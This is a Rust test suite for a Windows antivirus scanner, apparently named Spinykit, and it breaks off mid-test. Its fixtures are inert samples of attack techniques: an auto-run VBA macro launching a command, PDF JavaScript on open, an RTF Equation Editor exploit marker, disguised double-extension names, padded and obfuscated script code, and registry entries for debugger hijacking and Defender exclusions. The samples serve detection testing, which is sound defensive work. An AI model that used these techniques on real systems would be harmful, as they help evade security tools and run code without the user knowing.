use std::collections::{BTreeMap, HashSet};
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::atomic::AtomicBool;

use md5::Md5;
use sha2::{Digest, Sha256};

use crate::engine::{self, Cache, Known, Sigs};
use crate::{store, sys, update};

const BAD: &[u8] = b"pretend this is malware";

/// A temp folder deleted when the test ends, so test files never show up in the user's own scans of %TEMP%.
struct Tmp(PathBuf);
impl std::ops::Deref for Tmp {
    type Target = PathBuf;
    fn deref(&self) -> &PathBuf { &self.0 }
}
impl Drop for Tmp {
    fn drop(&mut self) { let _ = std::fs::remove_dir_all(&self.0); }
}

fn tmp() -> Tmp {
    // the clock alone repeats when parallel tests ask at the same moment, and one test's cleanup then deletes another's files
    static NEXT: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let n = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos();
    let k = NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let d = std::env::temp_dir().join(format!("spiny-test-{}-{n}-{k}", std::process::id()));
    std::fs::create_dir_all(&d).unwrap();
    Tmp(d)
}

fn sigs(rules: Option<&str>) -> Sigs {
    let mut known = Known::default();
    known.insert(&hex::encode(Sha256::digest(BAD)), "Test-Bad");
    Sigs { known, rules: rules.map(|r| yara_x::compile(r).unwrap()), deep: vec![], norm: None, member: None, clam: None, ver: "v1".into(), changed: vec![] }
}

/// (kind, name, path relative to `dir`) of every finding, sorted.
fn run(dir: &Path, sigs: &Sigs, cache: Option<&Cache>, ignored: &HashSet<String>) -> Vec<(String, String, String)> {
    let mut out = vec![];
    let stop = AtomicBool::new(false);
    engine::scan(engine::walk(vec![dir.into()]), sigs, cache, ignored, &stop, |_, _| {}, |f| {
        let short = f.path.strip_prefix(&format!("{}\\", dir.display())).unwrap_or(&f.path).replace('\\', "/");
        out.push((f.kind.to_string(), f.name, short));
    });
    out.sort();
    out
}

fn t(kind: &str, name: &str, path: &str) -> (String, String, String) {
    (kind.into(), name.into(), path.into())
}

fn zip_bytes(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
    for (name, data) in files {
        z.start_file(*name, opts).unwrap();
        z.write_all(data).unwrap();
    }
    z.finish().unwrap().into_inner()
}

#[test]
fn hash_match_in_subfolder_only() {
    let d = tmp();
    std::fs::create_dir(d.join("sub")).unwrap();
    std::fs::write(d.join("sub/bad.bin"), BAD).unwrap();
    std::fs::write(d.join("ok.txt"), b"hello").unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("threat", "Test-Bad", "sub/bad.bin")]);
}

#[test]
fn hash_list_match_in_a_package_folder_is_only_suspicious() {
    // the community list includes libraries phishing pages bundle; a package manager put this one there
    let d = tmp();
    std::fs::create_dir_all(d.join("node_modules/lib")).unwrap();
    std::fs::write(d.join("node_modules/lib/x.min.js"), BAD).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("suspicious", "Test-Bad", "node_modules/lib/x.min.js")]);
    // pnpm's content-addressed store holds the same libraries under hash names
    let d = tmp();
    std::fs::create_dir_all(d.join("pnpm/store/v3/files/04")).unwrap();
    std::fs::write(d.join("pnpm/store/v3/files/04/d691"), BAD).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("suspicious", "Test-Bad", "pnpm/store/v3/files/04/d691")]);
    // and inside an archive a package cache keeps (electron-builder's nsis.7z > elevate.exe)
    let d = tmp();
    std::fs::create_dir_all(d.join("node_modules")).unwrap();
    std::fs::write(d.join("node_modules/tools.zip"), zip_bytes(&[("bad.bin", BAD)])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("suspicious", "Test-Bad", "node_modules/tools.zip > bad.bin")]);
    assert_eq!(engine::clam_kind("YARA: DITEKSHEN_INDICATOR_TOOL_UAC_NSISUAC"), "suspicious");
}

#[test]
fn zip_member_and_nested_zip() {
    let d = tmp();
    std::fs::write(d.join("pack.zip"), zip_bytes(&[("inner/bad.bin", BAD), ("fine.txt", b"ok")])).unwrap();
    let inner = zip_bytes(&[("bad.bin", BAD)]);
    std::fs::write(d.join("outer.zip"), zip_bytes(&[("inner.zip", &inner)])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Test-Bad", "outer.zip > inner.zip > bad.bin"),
        t("threat", "Test-Bad", "pack.zip > inner/bad.bin"),
    ]);
}

#[test]
fn office_macros() {
    let d = tmp();
    std::fs::write(d.join("report.docm"), zip_bytes(&[("word/vbaProject.bin", b"vba")])).unwrap();
    std::fs::write(d.join("clean.docx"), zip_bytes(&[("word/document.xml", b"<w/>")])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("suspicious", "Office file with macros", "report.docm")]);
}

#[test]
fn document_exploits() {
    let d = tmp();
    std::fs::write(d.join("invoice.pdf"), b"%PDF-1.7\n<</OpenAction<</S/JavaScript/JS(app.alert(1))>>>>").unwrap();
    std::fs::write(d.join("cv.rtf"), b"{\\rtf1{\\object{\\*\\objclass Equation.3}{\\*\\objdata 0105}}}").unwrap();
    std::fs::write(d.join("plain.pdf"), b"%PDF-1.4\n<</Type/Catalog/OpenAction[3 0 R/Fit]>>").unwrap();
    // vbaProject.bin: an OLE2 file with the module source as one all-literal MS-OVBA chunk
    let src = b"Attribute VB_Name = \"M\"\r\nSub AutoOpen()\r\nShell \"calc\"\r\nEnd Sub";
    let mut body = vec![];
    src.chunks(8).for_each(|c| { body.push(0); body.extend_from_slice(c) });
    let mut bin = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1\x01".to_vec();
    bin.extend(((body.len() - 1) as u16 | 0xb000).to_le_bytes());
    bin.extend(body);
    std::fs::write(d.join("order.docm"), zip_bytes(&[("word/vbaProject.bin", &bin)])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Document: Auto-run macro runs commands", "order.docm"),
        t("threat", "Document: PDF runs JavaScript on open", "invoice.pdf"),
        t("threat", "Document: RTF Equation Editor exploit (CVE-2017-11882 / CVE-2018-0802)", "cv.rtf"),
    ]);
}

#[test]
fn yara_rule_and_prefilter() {
    let d = tmp();
    std::fs::write(d.join("x.ps1"), b"xx SPINY_MARKER xx").unwrap(); // script: YARA runs
    std::fs::write(d.join("holiday.jpg"), b"xx SPINY_MARKER xx").unwrap(); // photo: skipped for speed
    std::fs::write(d.join("renamed.jpg"), b"MZ SPINY_MARKER").unwrap(); // program disguised as photo
    let s = sigs(Some(r#"rule Spiny_Test { strings: $a = "SPINY_MARKER" condition: $a }"#));
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("threat", "YARA: Spiny_Test", "renamed.jpg"),
        t("threat", "YARA: Spiny_Test", "x.ps1"),
    ]);
}

#[test]
fn double_extension() {
    let d = tmp();
    std::fs::write(d.join("invoice.pdf.exe"), b"MZ").unwrap();
    std::fs::write(d.join("report.final.pdf"), b"%PDF").unwrap();
    std::fs::write(d.join("robots.txt.js"), b"export const GET = 1;").unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("suspicious", "Double extension", "invoice.pdf.exe")]);
    // inside an archive too, and the padded and "=" forms droppers use
    let d = tmp();
    std::fs::write(d.join("mail.zip"), zip_bytes(&[("docs/Nota.pdf=0712.exe.exe", b"MZ"), ("scan.jpg      .scr", b"MZ"),
                                                    ("readme.txt - Shortcut.lnk", b"L"), ("setup.exe", b"MZ")])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("suspicious", "Double extension", "mail.zip > docs/Nota.pdf=0712.exe.exe"),
                                                           t("suspicious", "Double extension", "mail.zip > scan.jpg      .scr")]);
}

#[test]
fn bundled_windows_dll() {
    let d = tmp();
    std::fs::write(d.join("cheat.zip"), zip_bytes(&[("Forza/msvcrt.dll", b"MZ"), ("Forza/Forza.exe", b"MZ"), ("docs/version.dll", b"text")])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()),
               [t("suspicious", "Unsigned copy of a Windows DLL inside an archive (DLL sideloading)", "cheat.zip > Forza/msvcrt.dll")]);
}

#[test]
fn cache_reused_for_unchanged_file() {
    let d = tmp();
    let f = d.join("bad.bin");
    std::fs::write(&f, BAD).unwrap();
    let cdir = tmp();
    let cache = Cache::open(&cdir.join("cache.redb")).unwrap();
    let s = sigs(None);
    run(&d, &s, Some(&cache), &HashSet::new());
    let key = f.to_string_lossy().to_string();
    let mut e = cache.get(&key).unwrap();
    e.sha256 = "0".repeat(64); // tamper the cached hash: an unchanged file must not be re-hashed
    cache.put(&[(key, e)]);
    assert_eq!(run(&d, &s, Some(&cache), &HashSet::new()), []);
}

#[test]
fn ignored_hash_is_silent() {
    let d = tmp();
    std::fs::write(d.join("bad.bin"), BAD).unwrap();
    let ignored = HashSet::from([hex::encode(Sha256::digest(BAD))]);
    assert_eq!(run(&d, &sigs(None), None, &ignored), []);
}

#[test]
fn excluded_folder_is_silent() {
    let d = tmp();
    for f in ["Dev/deep", "Dev2"] {
        std::fs::create_dir_all(d.join(f)).unwrap();
        std::fs::write(d.join(f).join("bad.bin"), BAD).unwrap();
    }
    let file = d.join("ignore.json");
    let entry = store::dir_entry(&d.join("DEV"));
    store::add_ignore(&entry, &file).unwrap();
    let ignored = store::load_ignore(&file);
    std::fs::remove_file(&file).unwrap();
    let found = run(&d, &sigs(None), None, &ignored);
    assert_eq!(found.len(), 1, "{found:?}"); // only Dev2: a name that merely starts the same is not excluded
    assert!(found[0].2.contains("Dev2"));
    store::add_ignore(&entry, &file).unwrap();
    store::remove_ignore(&entry, &file).unwrap();
    assert!(store::load_ignore(&file).is_empty());
}

#[test]
fn a_file_that_crashes_the_scanner_does_not_end_the_scan() {
    let d = tmp();
    for i in 0..20 { std::fs::write(d.join(format!("{i:02}-panics.spinytest")), "x").unwrap() } // more than there are workers
    std::fs::write(d.join("zz-bad.bin"), BAD).unwrap();
    let (mut n, mut found) = (0, vec![]);
    engine::scan(engine::walk(vec![d.to_path_buf()]), &sigs(None), None, &HashSet::new(), &AtomicBool::new(false), |_, _| n += 1, |f| found.push(f));
    assert_eq!(n, 1);
    assert_eq!(found.iter().filter(|f| f.kind == "info" && f.name.starts_with("Not checked")).count(), 20);
    assert!(found.iter().any(|f| f.kind == "threat" && f.path.ends_with("zz-bad.bin")), "{found:?}");
}

#[test]
fn the_rule_that_flags_scipy_is_left_out() {
    let d = tmp();
    std::fs::write(d.join("a.pyd"), b"MZ needle").unwrap();
    let hits = |name: &str| run(&d, &sigs(Some(&format!("rule {name} {{ strings: $a = \"needle\" condition: $a }}"))), None, &HashSet::new()).len();
    assert_eq!((hits("MALPEDIA_Win_Sadbridge_Auto"), hits("MALPEDIA_Win_Other_Auto")), (0, 1));
}

#[test]
fn code_hidden_behind_spaces_in_a_source_file_is_found() {
    let d = tmp();
    let (gap, code) = (" ".repeat(266), "a=b(c);".repeat(400));
    for (name, text) in [
        ("bad.config.mjs", format!("export default config;{gap}{code}\n")),
        ("indented.js", format!("{gap}{code}")),
        ("padding.js", format!("var a=\"{gap}\";{code}")),
        ("short.js", format!("let a = 1;{gap}// note\n{code}")),
        ("minified.js", code.repeat(3)),
    ] { std::fs::write(d.join(name), text).unwrap() }
    let found = run(&d, &sigs(None), None, &HashSet::new());
    assert!(found.len() == 1 && found[0].0 == "threat" && found[0].2.ends_with("bad.config.mjs"), "{found:?}");
    let node = |tail: &str| crate::script::injected(format!("{}{tail}", "_0x1a2b(1);".repeat(200)).as_bytes()).len();
    assert_eq!((node("require('fs');process.env.A"), node("document.title")), (1, 0));
}

#[test]
fn stop_scans_nothing() {
    let d = tmp();
    std::fs::write(d.join("bad.bin"), BAD).unwrap();
    let (stop, mut n, mut f) = (AtomicBool::new(true), 0, 0);
    engine::scan(engine::walk(vec![d.to_path_buf()]), &sigs(None), None, &HashSet::new(), &stop, |_, _| n += 1, |_| f += 1);
    assert_eq!((n, f), (0, 0));
}

#[test]
fn quarantine_restore_forget() {
    let (d, q) = (tmp(), tmp());
    let f = d.join("bad.bin");
    std::fs::write(&f, BAD).unwrap();
    let qid = store::quarantine(&f.to_string_lossy(), "Test-Bad", &q).unwrap();
    assert!(!f.exists());
    assert_ne!(std::fs::read(q.join(format!("{qid}.bin"))).unwrap(), BAD); // stored scrambled
    assert_eq!(store::list_quarantine(&q)[0]["reason"], "Test-Bad");
    let ignore = q.join("ignore.json");
    store::restore(&qid, &q, &ignore).unwrap();
    assert_eq!(std::fs::read(&f).unwrap(), BAD);
    assert!(store::load_ignore(&ignore).contains(&hex::encode(Sha256::digest(BAD))));
    assert!(store::list_quarantine(&q).is_empty());

    // items quarantined by older versions (one-byte XOR, no "v") still come back; a damaged copy doesn't
    let sha = hex::encode(Sha256::digest(BAD));
    std::fs::write(q.join("old.bin"), BAD.iter().map(|b| b ^ 0x5A).collect::<Vec<u8>>()).unwrap();
    store::write_json(&q.join("old.json"), &serde_json::json!({"path": d.join("old.bin"), "sha256": sha})).unwrap();
    store::restore("old", &q, &ignore).unwrap();
    assert_eq!(std::fs::read(d.join("old.bin")).unwrap(), BAD);
    std::fs::write(q.join("bent.bin"), b"not it").unwrap();
    store::write_json(&q.join("bent.json"), &serde_json::json!({"path": d.join("bent.bin"), "sha256": sha, "v": 2})).unwrap();
    assert!(store::restore("bent", &q, &ignore).is_err());
    assert!(!d.join("bent.bin").exists());
    store::forget("bent", &q);

    // a finding inside an archive moves the whole archive
    std::fs::write(d.join("a.zip"), b"zip").unwrap();
    let qid = store::quarantine(&format!("{} > x.exe", d.join("a.zip").display()), "r", &q).unwrap();
    assert!(!d.join("a.zip").exists());
    store::forget(&qid, &q);
    assert!(store::list_quarantine(&q).is_empty());
}

#[test]
fn settle_waits_until_stable() {
    let d = tmp();
    let f = d.join("new.exe");
    std::fs::write(&f, b"MZ").unwrap();
    let mut pending = store::Pending::from([(f.clone(), None), (d.join("gone.exe"), None)]);
    assert!(store::settle(&mut pending).is_empty()); // first look: maybe still downloading
    assert_eq!(pending.len(), 1); // vanished file dropped
    std::fs::write(&f, b"MZ more").unwrap();
    assert!(store::settle(&mut pending).is_empty()); // still growing
    assert_eq!(store::settle(&mut pending), [f]);
    assert!(pending.is_empty()); // handed out once
}

#[test]
fn changed_signature_files_are_noticed() {
    let d = tmp();
    std::fs::write(d.join("hashes.txt"), format!("{}\n", hex::encode(Sha256::digest(BAD)))).unwrap();
    let rules = yara_x::compile("rule t { condition: true }").unwrap();
    std::fs::write(d.join("rules.yrx"), update::seal(&rules).unwrap()).unwrap();
    // an install from before the hashes were recorded: nothing to compare with
    assert!(update::load_sigs(&d, false).changed.is_empty());
    store::write_json(&d.join("version.json"), &serde_json::json!({"files": update::sig_file_hashes(&d)})).unwrap();
    assert!(update::load_sigs(&d, false).changed.is_empty());
    std::fs::OpenOptions::new().append(true).open(d.join("rules.yrx")).unwrap().write_all(b"x").unwrap();
    std::fs::remove_file(d.join("hashes.txt")).unwrap();
    assert_eq!(update::load_sigs(&d, false).changed, ["hashes.txt", "rules.yrx"]);
}

#[test]
fn removed_autostart_entry_is_put_back() {
    use windows_sys::Win32::System::Registry::*;
    let key = format!(r"Software\SpinykitTest-{}\Run", std::process::id()); // never the real Run key
    assert!(sys::ensure_autostart(&key, "Spinykit")); // missing: written
    assert!(sys::get_autostart_in(&key, "Spinykit"));
    assert!(!sys::ensure_autostart(&key, "Spinykit")); // present: left alone
    sys::set_autostart_in(&key, false, "Spinykit");
    assert!(sys::ensure_autostart(&key, "Spinykit"));
    unsafe { RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(format!(r"Software\SpinykitTest-{}", std::process::id())).as_ptr()) };
}

#[test]
fn entries_that_block_spinykit() {
    use windows_sys::Win32::System::Registry::*;
    let test = format!(r"Software\SpinykitTest-self-{}\", std::process::id());
    let set = |path: &str, name: &str, kind: u32, data: &[u8]| unsafe {
        assert_eq!(RegSetKeyValueW(HKEY_CURRENT_USER, sys::wide(format!("{test}{path}")).as_ptr(), sys::wide(name).as_ptr(), kind,
                                   data.as_ptr() as _, data.len() as u32), 0);
    };
    let wide_bytes = |s: &str| sys::wide(s).iter().flat_map(|c| c.to_le_bytes()).collect::<Vec<u8>>();
    // the machine-wide keys, planted under a throwaway HKCU key (tests never write HKLM)
    set(r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\spinykit.exe", "Debugger", REG_SZ, &wide_bytes("svchost.exe"));
    let excl = r"SOFTWARE\Microsoft\Windows Defender\Exclusions";
    set(&format!(r"{excl}\Paths"), &store::data_dir().to_string_lossy(), REG_DWORD, &0u32.to_le_bytes());
    set(&format!(r"{excl}\Paths"), r"C:\Games", REG_DWORD, &0u32.to_le_bytes()); // not ours: not this check's business
    set(&format!(r"{excl}\Processes"), "Spinykit.exe", REG_DWORD, &0u32.to_le_bytes());
    set(r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\DisallowRun", "1", REG_SZ, &wide_bytes("spinykit.exe"));
    set(r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\DisallowRun", "2", REG_SZ, &wide_bytes("game.exe"));
    let found = engine::self_tamper_findings((false, &test), &test);
    unsafe { RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(test.trim_end_matches('\\')).as_ptr()) };
    let mut got: Vec<String> = found.iter().map(|f| format!("{} {}", f.kind, f.name)).collect();
    got.sort();
    assert_eq!(got, [
        format!("threat Microsoft Defender excludes Spinykit: {}", store::data_dir().display()),
        "threat Microsoft Defender excludes Spinykit: Spinykit.exe".into(),
        "threat Spinykit is blocked from starting (DisallowRun policy)".into(),
        "threat Spinykit is blocked from starting (IFEO debugger svchost.exe)".into(),
    ], "{found:?}");
}

#[test]
fn stopped_folder_watcher_is_restarted() {
    let d = tmp();
    let w = d.join("watched");
    std::fs::create_dir(&w).unwrap();
    let (tx, rx) = crossbeam_channel::unbounded();
    let mut watchers = sys::Watchers::new(tx);
    watchers.add(w.clone(), true);
    std::thread::sleep(std::time::Duration::from_millis(300));
    // the folder goes away under the watcher (malware deleting and recreating a watched folder): its thread ends
    std::fs::remove_dir_all(&w).unwrap();
    std::fs::create_dir(&w).unwrap();
    let end = std::time::Instant::now() + std::time::Duration::from_secs(10);
    while watchers.revive().is_empty() {
        assert!(std::time::Instant::now() < end, "watcher never stopped or wasn't restarted");
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    let f = w.join("new.exe");
    loop {
        std::fs::write(&f, b"MZ").unwrap();
        match rx.recv_deadline((std::time::Instant::now() + std::time::Duration::from_millis(250)).min(end)) {
            Ok(p) if p == f => break,
            _ => assert!(std::time::Instant::now() < end, "restarted watcher reports nothing"),
        }
    }
}

#[test]
fn watch_reports_changes_in_subfolders() {
    let d = tmp();
    std::fs::create_dir_all(d.join("a/b")).unwrap();
    let (tx, rx) = crossbeam_channel::unbounded();
    sys::watch(d.to_path_buf(), true, tx);
    let f = d.join(r"a\b\new.exe");
    // the watcher starts on its own thread and gives no ready signal: write until it reports the file
    // (a busy machine, e.g. the test suite in parallel, can take well over 200 ms to start it)
    let end = std::time::Instant::now() + std::time::Duration::from_secs(10);
    loop {
        std::fs::write(&f, b"MZ").unwrap();
        let next = (std::time::Instant::now() + std::time::Duration::from_millis(250)).min(end);
        match rx.recv_deadline(next) {
            Ok(p) if p == f => break,
            _ => assert!(std::time::Instant::now() < end, "no change reported for {}", f.display()),
        }
    }
}

#[test]
fn decoys_are_hidden_valid_docx_and_repaired() {
    use std::os::windows::fs::MetadataExt;
    let d = tmp();
    let (docs, desk) = (d.join("Documents"), d.join("Desktop"));
    std::fs::create_dir_all(&docs).unwrap();
    std::fs::create_dir_all(&desk).unwrap();
    let bait = store::decoy_bytes();
    let dirs = [docs.clone(), desk.clone(), d.join("missing")];
    let decoys = store::place_decoys(&dirs, &bait);
    assert_eq!(decoys, [docs.join(store::DECOY), desk.join(store::DECOY)]);
    for p in &decoys {
        assert!(std::fs::metadata(p).unwrap().file_attributes() & 2 != 0); // hidden
        assert!(!store::decoy_changed(p, &bait));
    }
    let mut z = zip::ZipArchive::new(std::fs::File::open(&decoys[0]).unwrap()).unwrap();
    assert!(z.by_name("word/document.xml").is_ok());
    drop(z);
    assert!(run(&docs, &sigs(None), None, &HashSet::new()).is_empty()); // our own decoy never looks bad in a scan
    std::fs::write(&decoys[0], b"encrypted!").unwrap(); // write keeps the hidden attribute
    std::fs::rename(&decoys[1], desk.join("x.locked")).unwrap();
    assert!(store::decoy_changed(&decoys[0], &bait) && store::decoy_changed(&decoys[1], &bait));
    store::place_decoys(&dirs, &bait);
    assert!(decoys.iter().all(|p| !store::decoy_changed(p, &bait)));
    assert_eq!(std::fs::read_dir(&desk).unwrap().count(), 2); // no temp file left behind
}

#[test]
fn lockers_names_the_process_holding_a_file() {
    let d = tmp();
    let f = d.join("held.docx");
    let held = std::fs::File::create(&f).unwrap();
    let who = sys::lockers(&f);
    assert!(who.iter().any(|(pid, exe)| *pid == std::process::id() && exe.to_lowercase().ends_with(".exe")), "{who:?}");
    drop(held);
    assert!(sys::lockers(&f).is_empty());
}

#[test]
fn seven_zip_and_tar_gz_via_bsdtar() {
    let d = tmp();
    let src = tmp();
    std::fs::create_dir(src.join("deep")).unwrap();
    std::fs::write(src.join("deep/bad.bin"), BAD).unwrap();
    let tar = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\tar.exe");
    for (fmt, name) in [("--format=7zip", "pack.7z"), ("-z", "pack.tar.gz")] {
        let ok = std::process::Command::new(&tar).args(["-c", fmt, "-f"]).arg(d.join(name)).arg("-C").arg(&*src).arg("deep").status().unwrap();
        assert!(ok.success());
    }
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Test-Bad", "pack.7z > deep/bad.bin"),
        t("threat", "Test-Bad", "pack.tar.gz > deep/bad.bin"),
    ]);
}

#[test]
fn java_programs_that_hide_their_code_are_flagged() {
    let mut x = 1u32;
    let noise: Vec<u8> = (0..100_000).map(|_| { x ^= x << 13; x ^= x >> 17; x ^= x << 5; x as u8 }).collect();
    let s = sigs(None);
    let names = |files: &[(&str, &[u8])]| engine::check_bytes(&zip_bytes(files), "a.jar", &s, &mut engine::Scanners::new(&s)).into_iter().map(|f| f.name).collect::<Vec<_>>();
    let loader = b"javax/crypto/Cipher defineClass and the rest of a class".as_slice();
    assert_eq!(names(&[("a/A.class", loader), ("b.dat", &noise)]), ["Java program that decrypts and runs hidden code"]);
    assert_eq!(include_bytes!("jar_model.bin").len(), 8 + crate::model::SCRIPT_DIM as usize);
    assert!(names(&[("a/A.class", b"javax/crypto/Cipher and the rest of a class"), ("b.dat", &noise)]).is_empty());
    assert!(names(&[("a/A.class", loader), ("b.dat", &noise), ("lib/B.class", &[7; 400_000])]).is_empty()); // a small part of a big program
    let list: Vec<String> = (0..12).map(|i| format!("a/{i}.class")).collect();
    assert_eq!(names(&list.iter().map(|n| (n.as_str(), b"x".as_slice())).collect::<Vec<_>>()), ["Java program with a faked file list"]);
}

#[test]
fn packed_files_are_opened_whatever_their_name_says() {
    let (d, src) = (tmp(), tmp());
    std::fs::write(src.join("bad.bin"), BAD).unwrap();
    let tar = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\tar.exe");
    let pack = |fmt: &str| {
        let f = src.join("out");
        assert!(std::process::Command::new(&tar).args(["-c", fmt, "-f"]).arg(&f).arg("-C").arg(&*src).arg("bad.bin").status().unwrap().success());
        std::fs::read(f).unwrap()
    };
    let gz = |data: &[u8], name: Option<&str>| {
        let b = flate2::GzBuilder::new();
        let mut z = match name { Some(n) => b.filename(n), None => b }.write(vec![], flate2::Compression::fast());
        std::io::Write::write_all(&mut z, data).unwrap();
        z.finish().unwrap()
    };
    let (seven, iso) = (pack("--format=7zip"), pack("--format=iso9660"));
    std::fs::write(d.join("a.bin.gz"), gz(BAD, None)).unwrap();
    std::fs::write(d.join("b.gz"), gz(BAD, Some("x/real.exe"))).unwrap();
    std::fs::write(d.join("c.zip"), &seven).unwrap();
    std::fs::write(d.join("d.gz"), &seven).unwrap();
    std::fs::write(d.join("e.iso.gz"), gz(&iso, None)).unwrap();
    std::fs::write(d.join("f.rar"), zip_bytes(&[("bad.bin", BAD)])).unwrap();
    std::fs::write(d.join("g.zip"), zip_bytes(&[("in/h.7z", &seven)])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("threat", "Test-Bad", "a.bin.gz > a.bin"),
        t("threat", "Test-Bad", "b.gz > real.exe"),
        t("threat", "Test-Bad", "c.zip > bad.bin"),
        t("threat", "Test-Bad", "d.gz > bad.bin"),
        t("threat", "Test-Bad", "e.iso.gz > e.iso > bad.bin"),
        t("threat", "Test-Bad", "f.rar > bad.bin"),
        t("threat", "Test-Bad", "g.zip > in/h.7z > bad.bin"),
    ]);
}

#[test]
fn clam_index_from_cvd() {
    let d = tmp();
    let (good, sect) = (b"clam test sample".as_slice(), b"section bytes".as_slice());
    let md5 = hex::encode(Md5::digest(BAD));
    let sha = hex::encode(Sha256::digest(good));
    let files = [
        ("main.hdb", format!("{md5}:{}:Clam.Test-Md5\n", BAD.len())),
        ("main.hsb", format!("{sha}:{}:Clam.Test-Sha\n", good.len())),
        ("main.mdb", format!("{}:{}:Clam.Test-Sect\n", sect.len(), hex::encode(Md5::digest(sect)))),
        ("main.fp", format!("{sha}:{}:fp\n", good.len())),
    ];
    let cvd = d.join("clamav");
    std::fs::create_dir(&cvd).unwrap();
    for name in ["main.cvd", "daily.cvd"] {
        let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
        {
            let mut tb = tar::Builder::new(&mut gz);
            for (n, text) in files.iter().filter(|_| name == "main.cvd") {
                let mut h = tar::Header::new_gnu();
                h.set_size(text.len() as u64);
                h.set_cksum();
                tb.append_data(&mut h, n, text.as_bytes()).unwrap();
            }
            tb.finish().unwrap();
        }
        let mut raw = format!("ClamAV-VDB:x:{}:", if name == "main.cvd" { 62 } else { 27000 }).into_bytes();
        raw.resize(512, b' ');
        raw.extend(gz.finish().unwrap());
        std::fs::write(cvd.join(name), raw).unwrap();
    }
    let (folder, version, count) = update::update_clam(&d).unwrap();
    assert_eq!((folder.as_str(), version.as_str(), count), ("clam-62-27000", "62-27000", 3));
    let clam = engine::Clam::open(&d.join(&folder)).unwrap();
    assert_eq!(clam.len(), 3);
    let mut s = sigs(None);
    s.known = Known::default();
    s.clam = Some(clam);
    let files = tmp();
    std::fs::write(files.join("x.bin"), BAD).unwrap();
    std::fs::write(files.join("trusted.bin"), good).unwrap(); // on the FP list: silent
    // a PE whose single section matches the .mdb entry
    let mut pe = vec![0u8; 0x200];
    pe[..2].copy_from_slice(b"MZ");
    pe[0x3C] = 0x40;
    pe[0x40..0x44].copy_from_slice(b"PE\0\0");
    pe[0x46] = 1; // one section
    let sec = 0x40 + 24; // optional header size 0
    pe[sec..sec + 5].copy_from_slice(b".text");
    pe[sec + 16..sec + 20].copy_from_slice(&(sect.len() as u32).to_le_bytes());
    pe[sec + 20..sec + 24].copy_from_slice(&0x100u32.to_le_bytes());
    pe[0x100..0x100 + sect.len()].copy_from_slice(sect);
    std::fs::write(files.join("prog.dat"), pe).unwrap();
    // the bare hand-built program may also look odd to the trained model; this test is about ClamAV
    let mut got = run(&files, &s, None, &HashSet::new());
    got.retain(|f| !f.1.starts_with(crate::model::VERDICT));
    assert_eq!(got, [
        t("threat", "ClamAV: Clam.Test-Md5", "x.bin"),
        t("threat", "ClamAV: Clam.Test-Sect", "prog.dat"),
    ]);
}

#[test]
fn bad_rules_are_skipped_not_fatal() {
    let src = "import \"pe\"\nrule Good { strings: $a = \"x\" condition: $a }\nrule Broken { condition: nope( }\nrule Good2 { condition: pe.number_of_sections > 0 }\n";
    let (rules, skipped) = update::compile_rules(src);
    assert_eq!((rules.iter().len(), skipped), (2, 1));
}

#[test]
fn shipped_list_has_eicar() {
    let k = Known::parse(include_str!("../../hashes.txt"));
    assert!(k.get(update::EICAR).is_some());
}

#[test]
fn running_programs_include_this_test() {
    let me = std::env::current_exe().unwrap().canonicalize().unwrap();
    let progs: BTreeMap<PathBuf, Vec<u32>> = sys::running_programs().into_iter().map(|(p, v)| (p.canonicalize().unwrap_or(p), v)).collect();
    assert!(progs[&me].contains(&std::process::id()));
}

#[test]
fn mark_of_the_web_and_signature() {
    let d = tmp();
    let f = d.join("tool.exe");
    std::fs::write(&f, b"MZ unsigned").unwrap();
    assert!(!sys::motw(&f).0);
    std::fs::write(format!("{}:Zone.Identifier", f.display()), "[ZoneTransfer]\nZoneId=3\n").unwrap();
    assert!(sys::motw(&f).0);
    assert!(!sys::is_signed(&f));
    let s = sigs(None);
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("suspicious", "Unsigned program from the internet", "tool.exe")]);
    let explorer = PathBuf::from(std::env::var("SystemRoot").unwrap()).join("explorer.exe");
    let curl = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\curl.exe");
    assert!(sys::is_signed(&explorer) || sys::is_signed(&curl));
}

#[test]
fn memory_scan_finds_marker_in_running_process() {
    // the marker is assembled at runtime, so it exists in the child's memory but not on its command line
    let mut child = std::process::Command::new("powershell")
        .args(["-NoProfile", "-Command", "$x = 'SPINY' + '_MEM_' + ('MARKER' * 2); Start-Sleep 30"])
        .spawn().unwrap();
    let rules = r#"rule Mem_Test { strings: $a = "SPINY_MEM_MARKERMARKER" wide ascii condition: $a }"#;
    // a path that doesn't exist: treated as an unsigned program (all memory read) whose file was deleted
